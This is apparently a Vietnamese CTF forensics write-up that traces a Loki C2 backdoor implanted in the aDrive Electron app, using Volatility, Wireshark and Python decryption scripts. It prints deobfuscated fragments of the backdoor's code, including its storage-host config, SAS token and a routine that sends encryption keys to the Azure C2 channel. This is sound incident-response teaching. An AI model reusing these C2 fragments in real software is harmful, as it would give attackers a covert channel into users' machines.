---
render_with_liquid: false
title: "DFIR 2025 Ⅲ - who is spyder"
date: 2025-11-29 10:00:00 +0700
categories: [DFIR]
tags: [CTF, DFIR Labs, Memory Dump, PCAP, Malware Analyst]
image:
  path: /assets/img/posts/lost-in-router.png
  alt: DFIR 2025 Ⅲ - who is spyder
---

Phần ba (cũng là phần cuối) của chuỗi DFIR 2025, nối tiếp ngay sau [Lost In Router](/posts/DFIR-2025-I-Lost-In-Router/) và [fake news](/posts/DFIR-2025-fake-news/). Ở phần trước mình đã tìm ra con malware giả dạng bản "update Chrome", nhưng nạn nhân vẫn cảm thấy máy mình đang bị theo dõi. Lần này handout vẫn là bộ pcap + memory dump của phần 2, nhưng trọng tâm chuyển hẳn sang memory: tìm ra một backdoor Loki C2 được cấy vào ứng dụng aDrive, giải mã kênh C2 chạy qua Azure Blob Storage và khôi phục các lệnh attacker đã gửi.

## Đề bài

> Although you have found the malware, I feel that something is still monitoring me on my computer. Please help me check it carefully. Thank you!
>
> Note: This is part of DFIR series chal, You would need information about the previous questions to solve it, Solve "DFIR 2025 Ⅰ - Lost In Router" and "DFIR 2025 Ⅱ - fake news" challenges before trying this.

- **Difficulty:** Insane
- **Handout:** giống DFIR 2025 Ⅱ - fake news (`capture.pcapng` + memory dump)
- **Flag format:** `r3ctfTF{...}`

## Q1: Malicious & hacked processes

> Submit the PIDs of all malicious processes and hacked processes, sorted in ascending numerical order and concatenated with underscores ('_').

Đề yêu cầu nộp PID của 2 nhóm process:

- **Malicious process**: process do attacker tạo ra, bản chất là mã độc.
- **Hacked process**: process của một phần mềm hợp pháp, nhưng đã bị attacker can thiệp để chạy code độc bên trong.

Đầu tiên mình liệt kê toàn bộ process bằng `pslist`:

```plaintext
vol -f dump.raw windows.pslist
```

<img width="1673" height="892" alt="image" src="https://github.com/user-attachments/assets/9ab2347d-12e4-4279-a432-3ff78f832238" />

Bỏ qua các process hệ thống, mình lọc ra được một loạt process khả nghi:

```plaintext
PID   PPID  ImageFileName  CreateTime
7800  1072  Obsidian.exe   2025-07-05 12:38:32
6940  1072  哔哩哔哩.exe    2025-07-05 12:39:15
9020  804   chrome.exe     2025-07-05 12:49:07
7292  1072  aDrive.exe     2025-07-05 13:05:00
6180  7292  aDrive.exe     2025-07-05 13:05:06
1272  7292  aDrive.exe     2025-07-05 13:05:06
7832  7292  aDrive.exe     2025-07-05 13:05:06
```

### chrome.exe (PID 9020)

Process này có nhiều điểm bất thường:

- PPID là 804, nhưng không có process nào mang PID 804 trong dump → process cha đã tự thoát sau khi spawn nó để xoá dấu vết.
- Chrome thật khi chạy luôn sinh ra hàng loạt process con (renderer, gpu-process, utility...). Còn PID 9020 chạy đơn độc, không có process con nào, chỉ có 4 thread.

Kết hợp với phần trước (người dùng bị lừa tải bản "update Chrome" giả), có thể kết luận chrome.exe 9020 là process độc hại.

### aDrive.exe (PID 7832)

Ba app Electron (Obsidian, bilibili, aDrive) đều có thể là mục tiêu bị cấy backdoor, nên mình kiểm tra đường dẫn và tham số của các process khả nghi:

```plaintext
vol -f dump.raw windows.cmdline --pid 9020 6940 5844 1168 7760 3756 4832 7336 7800 1444 1116 5704 7292 6180 1272 7832
```

<img width="1703" height="908" alt="image" src="https://github.com/user-attachments/assets/8b261e5e-fc99-4ead-8fae-c17e8a0cfab0" />

Phát hiện quan trọng nhất nằm ở tham số `--app-path` của các process renderer:

```plaintext
7832  aDrive.exe    --type=renderer ... --app-path="C:\Users\Administrator\AppData\Local\Programs\aDrive\resources\app"
3756  哔哩哔哩.exe  --type=renderer ... --app-path="C:\Program Files\bilibili\resources\app.asar"
```

Một app Electron bình thường đóng gói toàn bộ code trong file `resources\app.asar` (như bilibili). Riêng aDrive lại load code từ **thư mục** `resources\app\`. Đây là dấu hiệu đặc trưng của Loki C2: nó thay thế `app.asar` bằng thư mục `app\` chứa code JavaScript của mình, nên mỗi lần người dùng mở aDrive thì backdoor cũng chạy theo. Thêm vào đó, aDrive được mở lúc 13:05, sau giai đoạn tấn công ở phần 2.

Mình tìm hiểu thêm về Loki C2 qua repo: [Sec-Fork/Loki-2](https://github.com/Sec-Fork/Loki-2)

Trong cây process của aDrive, chỉ có renderer (PID 7832) là nơi thực thi code JS của app. Các process còn lại (main 7292, gpu-process 6180, network service 1272) chỉ là phần khung của Electron, không chạy code đó. Ở Q4, blob checkin mà agent gửi lên C2 cũng xác nhận điều này với trường `"PID": 7832`.

Vậy 9020 là mã độc giả danh Chrome, 7832 là aDrive bị Loki chiếm. Sắp xếp tăng dần:

**Answer:** `7832_9020`

## Q2: Encrypted channel host

> What is the host used by the encrypted channel?

Loki C2 không dùng server C2 truyền thống mà sử dụng **Azure Blob Storage** làm kênh liên lạc: attacker ghi task vào blob, agent đọc task, thực thi rồi ghi kết quả ngược lại vào blob. Dữ liệu trong các blob đều được mã hoá. Vì vậy host cần tìm chính là storage account Azure mà agent kết nối tới.

Dump memory của process bị hack (PID 7832) và tìm các chuỗi liên quan tới Azure Blob:

```plaintext
vol -f dump.raw -o out windows.memmap --pid 7832 --dump
strings -a out/pid.7832.dmp | grep -E "blob\.core\.windows\.net" | sort -u
```

<img width="1644" height="607" alt="image" src="https://github.com/user-attachments/assets/f9566981-30e8-4e17-884c-bdb3ca7bcb5d" />

Kết quả trả về storage account `cloud0984acv0udka54s78a.blob.core.windows.net`. Giá trị này khớp với trường `storageAccount` trong file cấu hình của Loki mà mình sẽ giải mã ở Q3.

**Answer:** `cloud0984acv0udka54s78a.blob.core.windows.net`

## Q3: Encryption parameters

> What are the encryption algorithm, encryption mode, key, and iv used in the encrypted channel?

### Trích xuất code của Loki

Đầu tiên, tìm các file mà Loki đã thả vào thư mục `resources\app` của aDrive:

```plaintext
vol -f dump.raw windows.filescan | grep -i "aDrive\\\\resources\\\\app"
```

```plaintext
0xd70a1a2c09f0  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\config.js
0xd70a1a2c0b80  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\file...
0xd70a1a2c0ea0  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\assembly.node
0xd70a1a2c1800  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\main.js
0xd70a1a2c1990  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\renderer.js
0xd70a1a2c1e40  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\package.json
0xd70a1a2c2480  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\COFFLoader.node
0xd70a1a2c2610  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\renderer.html
0xd70a1a2c2c50  \Users\Administrator\AppData\Local\Programs\aDrive\resources\app\scexec.node
```

Dump `config.js` và `main.js` ra để đọc:

```plaintext
mkdir loki
for a in 0xd70a1a2c09f0 0xd70a1a2c1800; do
  vol -f dump.raw -o loki windows.dumpfiles --virtaddr $a
done
```

### Deobfuscate

Mở `config.js` ra thì thấy code đã bị làm rối:

<img width="1697" height="852" alt="image" src="https://github.com/user-attachments/assets/45ab0115-52d7-45f1-9be8-36a93b1f4294" />

Code của Loki được làm rối bằng **obfuscator.io** (javascript-obfuscator), kiểu phổ biến nhất trong malware JS. Toàn bộ chuỗi thật được mã hoá (base64 + RC4) và nhét vào một mảng, chỉ được giải mã lúc chạy thông qua hàm kiểu `_0xce2d(index, key)`. Vì vậy tìm chuỗi trực tiếp trong file (`strings`, `grep`) sẽ không ra gì.

Để deobfuscate mình dùng [webcrack](https://webcrack.netlify.app/), tool chạy hoàn toàn trên trình duyệt, chuyên xử lý obfuscator.io. Kết quả với `config.js`:

```javascript
module.exports = {
  storageAccount: "cloud0984acv0udka54s78a.blob.core.windows.net",
  metaContainer: "mzl80liqhujwg",
  sasToken: "sv=2024-11-04&ss=bfqt&srt=sco&sp=rwdlacupiytfx&se=2025-09-01T13:01:05Z&st=2025-07-05T05:01:05Z&spr=https,http&sig=tlLQEkjRjUX4zJpYw%2FK7VDkbX%2BTlOCVNhWlkHa5h8fc%3D",
  p2pPort: 3000,
  mode: "egress"
};
```

| Trường | Ý nghĩa |
|---|---|
| `storageAccount` | Azure Storage mà Loki dùng làm kênh C2 (đáp án Q2) |
| `metaContainer` | Container chung, nơi agent đăng ký và lưu metadata (dùng cho Q6) |
| `sasToken` | Token để agent đọc/ghi blob. `spr=https,http` nghĩa là **cho phép HTTP**, nên traffic trong pcap không bị TLS che |
| `p2pPort` | Cổng cho chế độ P2P giữa các agent (không dùng ở đây) |
| `mode` | `egress`: agent tự kết nối ra ngoài tới Azure |

Trong config không có key/IV, nên mình tiếp tục deobfuscate `main.js`.

### Key/IV được sinh ngẫu nhiên

Trong `main.js`, mỗi agent khi khởi tạo sẽ tạo một object `Container` gồm tên container và một cặp key/IV sinh ngẫu nhiên:

```javascript
class Container {
  constructor() {
    this.name = generateUUID(10);
    this.key = generateAESKey();
    this.blobs = {
      checkin: "c-" + generateUUID(12),
      in: "i-" + generateUUID(12)
    };
  }
}

function generateAESKey() {
  return {
    key: crypto.randomBytes(32),
    iv: crypto.randomBytes(16)
  };
}
```

Toàn bộ dữ liệu trao đổi với C2 được mã hoá bằng key/IV này:

```javascript
crypto.createCipheriv("aes-256-cbc", key, iv);
```

Ngoài ra code còn có hàm `generateKeyAndIV()` dùng PBKDF2 (salt `fixed-salt`, 100000 vòng), nhưng hàm này chỉ phục vụ chế độ P2P (`this.config.password`, `p2p_aes`). Agent ở đây chạy `mode: "egress"` nên không dùng tới.

### Bắt key/IV trong pcap

Vì key/IV được random lúc chạy nên không thể tính lại từ code. Tuy nhiên, để phía attacker giải mã được, agent phải gửi chúng lên Azure. Ở bước INIT, agent gắn key/IV vào metadata của blob trong metaContainer:

```javascript
await Blob_Set_Metadata(global.agent.metaContainer, global.agent.agentid, {
  stat: Date.now(),
  signature: await func_Base64_Encode(JSON.stringify(global.agent.container.key.key)),
  hash: await func_Base64_Encode(JSON.stringify(global.agent.container.key.iv)),
  link: global.agent.agentid
});
```

Hàm `Blob_Set_Metadata` biến mỗi trường thành một header `x-ms-meta-*` và gửi bằng request PUT qua **cổng 80**:

```javascript
async function Blob_Set_Metadata(container, blob, meta) {
  const path = "/" + container + "/" + blob + "?comp=metadata&" + global.agent.sasToken;
  const headers = { "x-ms-version": "2022-11-02", ... };
  for (const [k, v] of Object.entries(meta)) {
    headers["x-ms-meta-" + k.toLowerCase()] = v;
  }
  return await func_Web_Request({ method: "PUT", hostname: global.agent.storageAccount, path, port: 80, headers });
}
```

Request này nằm nguyên văn trong pcap. Lọc trong Wireshark:

```plaintext
http.request.method == "PUT" && http.request.uri contains "comp=metadata"
```

<img width="1282" height="1016" alt="image" src="https://github.com/user-attachments/assets/ee6ea357-f103-4707-a814-7a40d91dcba3" />

Lấy được 2 header:

```plaintext
x-ms-meta-signature: eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzQ4LDgxLDE4OCwxNDksMTU5LDExMywxMywyMDMsMjIsOTAsODcsMTU2LDMwLDIxMiw2Myw5Miw4NiwxMjYsMzAsNTcsMzQsMjQ5LDcyLDE4NCw4NywxMzksODUsNjAsMTEzLDQzLDg0LDIxXX0=
x-ms-meta-hash:      eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzIzLDEwNSwxMzUsNzcsMjAwLDExLDI1LDExLDIzMSwxNDMsNjYsMjU0LDExMCwxNDUsMTgyLDIzMF19
```

Giải mã base64 ra chuỗi JSON của một `Buffer` trong Node.js (`{"type":"Buffer","data":[48,81,188,...]}`). Mình viết script ngắn chuyển mảng byte sang hex:

```python
import base64, json
sig = "eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzQ4LDgxLDE4OCwxNDksMTU5LDExMywxMywyMDMsMjIsOTAsODcsMTU2LDMwLDIxMiw2Myw5Miw4NiwxMjYsMzAsNTcsMzQsMjQ5LDcyLDE4NCw4NywxMzksODUsNjAsMTEzLDQzLDg0LDIxXX0="
h   = "eyJ0eXBlIjoiQnVmZmVyIiwiZGF0YSI6WzIzLDEwNSwxMzUsNzcsMjAwLDExLDI1LDExLDIzMSwxNDMsNjYsMjU0LDExMCwxNDUsMTgyLDIzMF19"
print(bytes(json.loads(base64.b64decode(sig))["data"]).hex())
print(bytes(json.loads(base64.b64decode(h))["data"]).hex())
```

```plaintext
key = 3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415
iv  = 1769874dc80b190be78f42fe6e91b6e6
```

Key 32 byte ứng với AES-256, IV 16 byte, mode CBC.

**Answer:** `aes_cbc_3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415_1769874dc80b190be78f42fe6e91b6e6`

## Q4: File the attacker finally attempted to obtain

> What was the file name of the content that the attacker finally attempted to obtain?

Có key/IV rồi, bước tiếp theo là giải mã nội dung kênh C2 để xem attacker đã ra những lệnh gì.

### Cơ chế nhận task và trả kết quả của Loki

Đọc `main.js` đã deobfuscate, agent liên tục đọc blob `i-xxxxxxxxxxxx` trong container riêng của nó. Nếu blob có dữ liệu thì agent xoá blob rồi giải mã task:

```javascript
async function HandleTask() {
  let res = await func_Blob_Read(global.agent.container.name, global.agent.container.blobs.in);
  if (res.status === 200) {
    await clearBlob(global.agent.container.name, global.agent.container.blobs.in);
    if (res.data) {
      let task = await parseTask(res.data);
      await DoTask(task);
    }
  }
}

async function parseTask(data) {
  const hex = await func_Base64_Decode(data);
  const plain = await func_Decrypt(hex, global.agent.container.key.key, global.agent.container.key.iv);
  const t = JSON.parse(plain);
  return new Task(t.outputChannel, t.command, t.uploadChannel, t.taskid);
}
```

Kết quả thực thi lệnh được mã hoá ngược lại theo cùng cách rồi ghi vào blob `outputChannel`:

```javascript
output = await func_Encrypt(output, key, iv);   // AES-256-CBC, output dạng hex
output = await func_Base64_Encode(output);
await send_output(global.agent.container.name, task.outputChannel, output);
```

Như vậy cả task lẫn output đều có dạng:

```plaintext
base64( hex( AES-256-CBC(plaintext) ) )
```

### Thử giải mã từ pcap

Vì toàn bộ giao tiếp đi qua HTTP, mình export tất cả object liên quan tới storage account trong Wireshark: **File → Export Objects → HTTP**, lọc theo `cloud0984`, **Save All**.

<img width="1917" height="1002" alt="image" src="https://github.com/user-attachments/assets/cbc7de0b-e004-4c04-b5a1-67c539982f74" />

Sau đó giải mã hàng loạt bằng key/IV ở Q3:

```python
import base64, binascii, os, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = bytes.fromhex("3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415")
IV  = bytes.fromhex("1769874dc80b190be78f42fe6e91b6e6")

def dec(ct):
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)

for name in sorted(os.listdir(sys.argv[1])):
    data = open(os.path.join(sys.argv[1], name), "rb").read().strip()
    if not data:
        continue
    try:
        out = dec(binascii.unhexlify(base64.b64decode(data)))   # task / output
    except Exception:
        try:
            out = dec(data)                                      # file upload
        except Exception:
            continue
    print(f"===== {name} =====")
    print(out.decode("utf-8", "replace"))
```

```plaintext
python3 decrypt_loki.py blobs/
```

<img width="1467" height="747" alt="image" src="https://github.com/user-attachments/assets/c2648eca-a2fd-4585-8bd2-413ac98d42aa" />

Kết quả chỉ có duy nhất blob checkin (`c-ta2eedd09d73`), tức thông tin hệ thống agent gửi lên khi khởi tạo:

```plaintext
{
 "hostname": "DESKTOP-EFOP1GE",
 "username": "Administrator",
 "osType": "Windows_NT",
 "osRelease": "10.0.19045",
 "platform": "win32",
 "arch": "x64",
 "PID": 7832,
 "Process": "C:\\Users\\Administrator\\AppData\\Local\\Programs\\aDrive\\aDrive.exe",
 "IP": ["192.168.120.132"],
 "mode": "egress"
}
```

Không có blob task hay output nào, nghĩa là các lệnh attacker gửi sau đó không nằm trong pcap.

### Khôi phục task từ memory

Agent giải mã task ngay trong process, nên cả blob mã hoá lẫn plaintext đều có thể còn sót lại trong heap của PID 7832. Mình viết script quét toàn bộ chuỗi base64 trong memory của process (cả ASCII lẫn UTF-16) và thử giải mã theo định dạng của Loki:

```python
import re, base64, binascii, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

KEY = bytes.fromhex("3051bc959f710dcb165a579c1ed43f5c567e1e3922f948b8578b553c712b5415")
IV  = bytes.fromhex("1769874dc80b190be78f42fe6e91b6e6")
data = open(sys.argv[1], "rb").read()

seen = set()
pat8  = re.compile(rb"[A-Za-z0-9+/]{44,}={0,2}")
pat16 = re.compile(rb"(?:[A-Za-z0-9+/=]\x00){44,}")
cands = pat8.findall(data) + [m.replace(b"\x00", b"") for m in pat16.findall(data)]
for c in cands:
    if c in seen: continue
    seen.add(c)
    try:
        ct = binascii.unhexlify(base64.b64decode(c))
        pt = unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(ct), 16)
        print(pt.decode("utf-8", "replace")); print("-" * 60)
    except Exception:
        pass
```

```plaintext
vol -f dump.raw -o out windows.memmap --pid 7832 --dump
python3 scan.py out/pid.7832.dmp
```

<img width="1412" height="897" alt="image" src="https://github.com/user-attachments/assets/5ce74359-cf70-401f-9843-7118aa02f560" />

Khôi phục được 3 task attacker đã gửi cùng output tương ứng.

**Task 1:** xem thư mục làm việc hiện tại

```plaintext
{"outputChannel":"o-6bydl6mz04s","uploadChannel":"u-m41zz81jjjd","command":"pwd","taskid":"mrgludm49ta","status":"processing"}
```

```plaintext
C:\Users\Administrator\AppData\Local\Programs\aDrive
```

**Task 2:** liệt kê biến môi trường

```plaintext
{"outputChannel":"o-agof53l66r4","uploadChannel":"u-ph395zvn7b","command":"env","taskid":"hsyt0r27jlo","status":"processing"}
```

```plaintext
{
  "COMPUTERNAME": "DESKTOP-EFOP1GE",
  "USERNAME": "Administrator",
  "USERPROFILE": "C:\\Users\\Administrator",
  ...
}
```

**Task 3:** đọc nội dung file

```plaintext
{"outputChannel":"o-gmeeygqhsg4","uploadChannel":"u-xcldl61xgul","command":"cat esay_l0k1_N0_https","taskid":"38x9tjvzcqq","status":"processing"}
```

```plaintext
[!] Error: ENOENT: no such file or directory, open 'C:\Users\Administrator\AppData\Local\Programs\aDrive\esay_l0k1_N0_https'
```

Sau khi trinh sát bằng `pwd` và `env`, attacker dùng `cat` để lấy nội dung file `esay_l0k1_N0_https`. Lệnh thất bại vì file không tồn tại trong thư mục làm việc, nên đây đúng là nội dung attacker "attempted to obtain". Bản thân tên file cũng là lời nhắc: Loki trong challenge này giao tiếp hoàn toàn qua HTTP, không có HTTPS.

**Answer:** `esay_l0k1_N0_https`

## Q5: C2 infrastructure

> What is the C2 infrastructure utilized by attackers to maintain persistent access? (Case-sensitive)

Bộ file trong thư mục `aDrive\resources\app` ở Q3 là đặc trưng của **Loki C2**, một framework C2 viết bằng JavaScript, chuyên backdoor các ứng dụng Electron:

- `main.js`, `renderer.js`, `renderer.html`, `package.json` thay thế code gốc của app. Mỗi lần người dùng mở aDrive, agent Loki chạy theo, nhờ đó attacker duy trì được quyền truy cập lâu dài.
- `scexec.node`, `assembly.node`, `COFFLoader.node` là các module native của Loki, dùng để chạy shellcode, .NET assembly và BOF (Beacon Object File) trong memory.

Code trong `main.js` cũng khớp với cách hoạt động của Loki: nạp đúng 3 module native trên, dùng Azure Blob Storage làm kênh C2, mỗi agent có một container riêng và đăng ký qua metaContainer:

```javascript
global.scexecNodePath = "./scexec.node";
global.assemblyNodePath = "./assembly.node";
global.path_coffloader = "./COFFLoader.node";
global.STORAGE_ACCOUNT = config.storageAccount;
global.META_CONTAINER = config.metaContainer;
global.SAS_TOKEN = config.sasToken;
```

**Answer:** `Loki`

## Q6: Storage containers

> What is the name of the storage container used by Loki? If there are multiple containers sorted in the order of usage, concatenate them using '_'

Loki dùng 2 loại container trong Azure Blob Storage:

1. **metaContainer**: container chung, nơi các agent đăng ký. Tên được cấu hình sẵn trong `config.js`:

```javascript
module.exports = {
  storageAccount: "cloud0984acv0udka54s78a.blob.core.windows.net",
  metaContainer: "mzl80liqhujwg",
  ...
};
```

2. **Agent container**: container riêng của từng agent, tên được sinh ngẫu nhiên khi agent khởi tạo:

```javascript
class Container {
  constructor() {
    this.name = generateUUID(10);   // 1 chữ cái + 9 ký tự hex
    ...
  }
}
```

Thứ tự sử dụng nằm trong hàm `init()`. Agent tạo metaContainer trước, ghi tên container riêng và key/IV vào đó, rồi mới tạo container riêng của mình:

```javascript
debug("[INIT] Creating metaContainer " + global.agent.metaContainer);
await func_Container_Create(global.agent.metaContainer);
await func_Blob_Create(global.agent.metaContainer, global.agent.agentid, global.agent.container.name);
await Blob_Set_Metadata(global.agent.metaContainer, global.agent.agentid, { ... });

debug("[INIT] Creating agent container " + global.agent.container.name);
await func_Container_Create(global.agent.container.name);
```

Tên container riêng lấy từ pcap. Lọc các request tạo container:

```plaintext
http.request.uri contains "restype=container"
```

<img width="1917" height="812" alt="image" src="https://github.com/user-attachments/assets/3667427b-3b42-48c5-9bb6-cc056aaeb939" />

```plaintext
PUT /mzl80liqhujwg?restype=container&sv=2024-11-04&...
PUT /yb19591910?restype=container&sv=2024-11-04&...
```

`yb19591910` đúng định dạng của `generateUUID(10)`, và blob checkin `c-ta2eedd09d73` đã giải mã ở Q4 cũng nằm trong container này (`/yb19591910/c-ta2eedd09d73`).

**Answer:** `mzl80liqhujwg_yb19591910`

## Flag

Submit đủ 6 câu và mình thu được flag:

<img width="1832" height="770" alt="image" src="https://github.com/user-attachments/assets/a4a5d0f4-da25-48ad-8be9-2087558ce186" />

```plaintext
r3ctf{66c6881d7e6260e7ac4b05a3436a88b94c42cf2d93daec309675f1c21cc155a2}
```

## Tổng kết

Ghép cả 3 phần lại, chuỗi tấn công hoàn chỉnh như sau:

1. **Lost In Router:** attacker khai thác subconverter trên router OpenWrt, chiếm tên miền nội bộ `portal.r3.internal` và chuyển hướng sang trang giả trên Netlify.
2. **fake news:** nạn nhân truy cập trang nội bộ bị giả mạo, bị lừa tải bản "update Chrome" và chạy mã độc.
3. **who is spyder:** mã độc sinh ra `chrome.exe` (PID 9020), sau đó cấy Loki C2 vào aDrive bằng cách thay `app.asar` bằng thư mục `resources\app`. Agent Loki (PID 7832) dùng Azure Blob Storage `cloud0984acv0udka54s78a` làm kênh C2, mã hoá AES-256-CBC với key/IV random nhưng lại gửi chúng qua HTTP trong metadata blob. Nhờ đó mình giải mã được và khôi phục từ memory các lệnh `pwd`, `env`, `cat esay_l0k1_N0_https`.

Bài học rút ra: một backdoor nằm trong app hợp pháp rất khó phát hiện bằng cách nhìn danh sách process đơn thuần. Những chi tiết nhỏ như `--app-path` trỏ vào thư mục thay vì `app.asar` mới là manh mối quyết định.
